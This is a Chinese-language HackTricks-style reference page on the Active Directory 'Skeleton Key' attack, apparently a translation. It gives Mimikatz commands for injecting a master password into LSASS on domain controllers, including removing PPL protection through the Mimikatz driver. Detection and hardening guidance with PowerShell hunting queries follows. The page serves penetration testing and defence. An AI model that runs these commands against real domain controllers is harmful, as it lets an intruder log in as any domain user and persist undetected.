# <span class="translation-source-anchor" id="skeleton-key"></span>骨架密钥

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="skeleton-key-attack"></span>骨架密钥攻击

**骨架密钥攻击**是一种技术，攻击者通过向每个域控制器的 LSASS 进程中**注入主密码**，从而**绕过 Active Directory 身份验证**。注入后，主密码（默认为 **`mimikatz`**）可用于以**任何域用户**身份进行身份验证，同时该用户的真实密码仍然有效。<sup>[[1]](#references)[[2]](#references)</sup>

关键信息：

- 需要在每台 DC 上具备 **Domain Admin/SYSTEM + SeDebugPrivilege** 权限，并且必须在**每次重启后重新应用**。<sup>[[2]](#references)</sup>
- 经典的 Mimikatz 实现会修补 **NTLM** 和 **Kerberos RC4（etype 0x17）** 验证路径；仅使用 AES 的身份验证**不会通过 RC4 钩子接受该骨架密码**。<sup>[[2]](#references)</sup>
- 可能与第三方 LSA 身份验证包或其他智能卡/MFA 提供程序冲突。<sup>[[2]](#references)</sup>
- Mimikatz 模块接受可选开关 `/letaes`，可在出现兼容性问题时避免触及 Kerberos/AES 钩子。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="execution"></span>执行

经典的、未受 PPL 保护的 LSASS：

```text
mimikatz # privilege::debug
mimikatz # misc::skeleton
```

如果 **LSASS 以受保护进程轻型（PPL）模式运行**，则会阻止用户模式调试访问。以下历史 Mimikatz 操作步骤会加载其内核驱动程序，并在修补 LSASS 前移除保护。Credential Guard 是一种独立的隔离控制，不应与 PPL 混为一谈。<sup>[[3]](#references)[[4]](#references)</sup>

```text
mimikatz # privilege::debug
mimikatz # !+
mimikatz # !processprotect /process:lsass.exe /remove   # drop PPL
mimikatz # misc::skeleton                               # inject master password 'mimikatz'
```

注入后，使用任意域账户进行身份验证，但密码应使用 `mimikatz`（或操作员设置的值）。在多 DC 环境中，记得对**所有 DC**重复此操作。

## <span class="translation-source-anchor" id="mitigations"></span>缓解措施

- **日志监控**
  - 系统**事件 ID 7045**（服务/驱动程序安装），用于检测 `mimidrv.sys` 等未签名驱动程序。
  - **Sysmon**：事件 ID 7（驱动程序加载），用于检测 `mimidrv.sys`；事件 ID 10，用于检测非系统进程对 `lsass.exe` 的可疑访问。
  - 安全**事件 ID 4673/4611**，用于检测敏感权限使用或 LSA 身份验证包注册异常；将其与来自 DC、使用 RC4（etype 0x17）的异常 4624 登录事件关联分析。
- **强化 LSASS**
  - 在支持的情况下，保持启用 **RunAsPPL** 和 **Credential Guard**。两者提供不同的保护措施，结合使用可以提高修改或提取 LSASS 机密信息所需的成本，并增加此类尝试的遥测信息。<sup>[[4]](#references)</sup>
  - 在可能的情况下禁用旧版 **RC4**；将 Kerberos 票证限制为仅使用 AES，可阻断骨架密钥所利用的 RC4 钩子路径。<sup>[[2]](#references)</sup>
- 快速 PowerShell 搜查：
  - 检测未签名的内核驱动程序安装：`Get-WinEvent -FilterHashtable @{Logname='System';ID=7045} | ?{$_.message -like "*Kernel Mode Driver*"}`
  - 搜寻 Mimikatz 驱动程序：`Get-WinEvent -FilterHashtable @{Logname='System';ID=7045} | ?{$_.message -like "*Kernel Mode Driver*" -and $_.message -like "*mimidrv*"}`
  - 验证重启后是否已强制实施 PPL：`Get-WinEvent -FilterHashtable @{Logname='System';ID=12} | ?{$_.message -like "*protected process*"}`

如需更多凭据强化指南，请查看 [Windows 凭据保护](../stealing-credentials/credentials-protections.md)。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Netwrix – Active Directory 中的 Skeleton Key 攻击（2022）](https://blog.netwrix.com/2022/11/29/skeleton-key-attack-active-directory/)
- [2] [TheHacker.recipes – Skeleton key（2026）](https://www.thehacker.recipes/ad/persistence/skeleton-key/)
- [3] [TheHacker.Tools – Mimikatz misc::skeleton 模块](https://tools.thehacker.recipes/mimikatz/modules/misc/skeleton)
- [4] [Microsoft Learn — 配置其他 LSA 保护](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)

{{#include ../../banners/hacktricks-training.md}}
